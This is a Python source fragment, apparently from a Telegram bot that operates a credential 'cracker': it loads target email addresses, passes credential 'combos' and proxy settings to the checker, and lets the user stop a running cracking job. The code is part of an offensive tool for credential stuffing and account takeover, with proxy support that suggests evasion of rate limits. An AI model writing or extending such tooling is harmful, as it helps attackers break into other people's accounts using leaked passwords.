    if text.lower() == 'skip':
        ask_show_option(bot, message.chat.id, user_id, combos, [], use_proxy, proxies)
    else:
        targets = [t.strip() for t in text.replace(',', '\n').split('\n') if '@' in t.strip()]
        if targets:
            bot.send_message(message.chat.id, f"✅ Loaded `{len(targets)}` target(s)", parse_mode='Markdown')
            ask_show_option(bot, message.chat.id, user_id, combos, targets, use_proxy, proxies)
        else:
            ask_show_option(bot, message.chat.id, user_id, combos, [], use_proxy, proxies)


def handle_cracker_stop(bot, call, user_id):
    import sys
    main_module = sys.modules['__main__']
    if hasattr(main_module, 'current_cracker') and main_module.current_cracker:
        main_module.current_cracker.stop()
        bot.answer_callback_query(call.id, "🛑 Stopping cracker... Please wait.", show_alert=False)
        bot.edit_message_text(
            "🛑 *Stopping Cracker...*\n\nPlease wait while the current checks complete.",
            call.message.chat.id,
            call.message.message_id,
            parse_mode='Markdown'
        )
    else:
        bot.answer_callback_query(call.id, "No active cracker to stop.", show_alert=True)